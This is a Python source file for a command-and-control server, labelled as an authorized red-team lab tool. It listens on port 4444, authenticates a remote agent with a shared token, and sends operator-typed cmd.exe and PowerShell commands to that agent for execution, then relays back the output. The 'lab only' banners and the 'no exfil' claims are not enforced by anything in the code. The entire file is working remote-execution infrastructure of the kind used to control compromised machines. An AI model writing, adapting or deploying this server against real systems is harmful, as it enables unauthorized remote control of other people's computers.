#!/usr/bin/env python3
"""
c2_server.py — Lightweight authorized Red Team lab C2 server
Strictly for authorized lab testing only.
CMD / PowerShell remote execution only. No persistence, no evasion, no exfil.
"""

import socket
import threading
import logging
import argparse
import sys
from datetime import datetime, timezone

# ---------------------------------------------------------------------------
# Config defaults (override via CLI)
# ---------------------------------------------------------------------------
DEFAULT_HOST = "0.0.0.0"
DEFAULT_PORT = 4444
DEFAULT_TOKEN = "lab-secret-change-me"
RECV_BUFFER = 65536
LOG_FILE = "c2_audit.log"

# ---------------------------------------------------------------------------
# Audit logger
# ---------------------------------------------------------------------------
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S",
    handlers=[
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
        logging.StreamHandler(sys.stdout),
    ],
)
log = logging.getLogger("c2_server")


class C2Server:
    def __init__(self, host: str, port: int, token: str):
        self.host = host
        self.port = port
        self.token = token
        self.sock = None
        self.client = None
        self.client_addr = None
        self.lock = threading.Lock()
        self.running = False

    def start(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.host, self.port))
        self.sock.listen(1)
        self.running = True
        log.info(f"C2 server listening on {self.host}:{self.port}")
        log.info("Waiting for agent connection (token required)...")

        accept_thread = threading.Thread(target=self._accept_loop, daemon=True)
        accept_thread.start()

        self._operator_loop()

    def _accept_loop(self):
        while self.running:
            try:
                conn, addr = self.sock.accept()
                log.info(f"Incoming connection from {addr}")
                # Token handshake
                conn.settimeout(10.0)
                try:
                    data = conn.recv(RECV_BUFFER)
                    if not data:
                        conn.close()
                        continue
                    msg = data.decode("utf-8", errors="replace").strip()
                    if not msg.startswith("AUTH "):
                        log.warning(f"Rejected {addr}: missing AUTH prefix")
                        conn.sendall(b"AUTH_FAIL\n")
                        conn.close()
                        continue
                    presented = msg[5:].strip()
                    if presented != self.token:
                        log.warning(f"Rejected {addr}: invalid token")
                        conn.sendall(b"AUTH_FAIL\n")
                        conn.close()
                        continue
                    conn.sendall(b"AUTH_OK\n")
                    conn.settimeout(None)
                    with self.lock:
                        if self.client is not None:
                            try:
                                self.client.close()
                            except Exception:
                                pass
                        self.client = conn
                        self.client_addr = addr
                    log.info(f"Agent authenticated from {addr}")
                except socket.timeout:
                    log.warning(f"Auth timeout from {addr}")
                    conn.close()
                except Exception as e:
                    log.error(f"Auth error from {addr}: {e}")
                    try:
                        conn.close()
                    except Exception:
                        pass
            except OSError:
                if self.running:
                    log.error("Accept loop error")
                break

    def _operator_loop(self):
        print("\n=== C2 Operator Console ===")
        print("Commands:")
        print("  cmd <command>   → run via cmd.exe /c")
        print("  ps  <command>   → run via powershell.exe -Command")
        print("  help            → show this help")
        print("  exit / quit     → shut down server")
        print("===========================\n")

        while self.running:
            try:
                line = input("c2> ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break

            if not line:
                continue

            low = line.lower()
            if low in ("exit", "quit"):
                break
            if low == "help":
                print("  cmd <command>   → run via cmd.exe /c")
                print("  ps  <command>   → run via powershell.exe -Command")
                print("  exit / quit     → shut down server")
                continue

            if not (line.startswith("cmd ") or line.startswith("ps ")):
                print("[!] Prefix required: 'cmd <command>' or 'ps <command>'")
                continue

            with self.lock:
                client = self.client
                addr = self.client_addr

            if client is None:
                print("[!] No agent connected. Waiting...")
                continue

            try:
                payload = (line + "\n").encode("utf-8")
                client.sendall(payload)
                log.info(f"SENT to {addr}: {line}")

                # Receive response (length-prefixed)
                header = b""
                while b"\n" not in header:
                    chunk = client.recv(1)
                    if not chunk:
                        raise ConnectionError("Agent disconnected during header")
                    header += chunk
                length_str = header.decode("utf-8", errors="replace").strip()
                try:
                    length = int(length_str)
                except ValueError:
                    print(f"[!] Bad length header from agent: {length_str!r}")
                    continue

                data = b""
                while len(data) < length:
                    chunk = client.recv(min(RECV_BUFFER, length - len(data)))
                    if not chunk:
                        raise ConnectionError("Agent disconnected during body")
                    data += chunk

                output = data.decode("utf-8", errors="replace")
                print("--- agent output ---")
                print(output, end="" if output.endswith("\n") else "\n")
                print("--- end ---")
                log.info(f"RECV from {addr}: {len(data)} bytes")
            except (ConnectionError, BrokenPipeError, OSError) as e:
                print(f"[!] Agent connection lost: {e}")
                log.warning(f"Agent lost ({addr}): {e}")
                with self.lock:
                    try:
                        if self.client:
                            self.client.close()
                    except Exception:
                        pass
                    self.client = None
                    self.client_addr = None
            except Exception as e:
                print(f"[!] Error: {e}")
                log.error(f"Operator loop error: {e}")

        self.shutdown()

    def shutdown(self):
        self.running = False
        with self.lock:
            if self.client:
                try:
                    self.client.close()
                except Exception:
                    pass
                self.client = None
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass
        log.info("Server shut down")


def main():
    parser = argparse.ArgumentParser(
        description="Lightweight authorized lab C2 server (CMD / PowerShell only)"
    )
    parser.add_argument("--host", default=DEFAULT_HOST, help=f"Bind address (default: {DEFAULT_HOST})")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help=f"Port (default: {DEFAULT_PORT})")
    parser.add_argument("--token", default=DEFAULT_TOKEN, help="Shared secret token")
    args = parser.parse_args()

    print("=" * 60)
    print("  AUTHORIZED LAB USE ONLY")
    print("  No persistence • No privilege escalation • No evasion • No exfil")
    print("=" * 60)

    server = C2Server(args.host, args.port, args.token)
    try:
        server.start()
    except KeyboardInterrupt:
        server.shutdown()


if __name__ == "__main__":
    main()
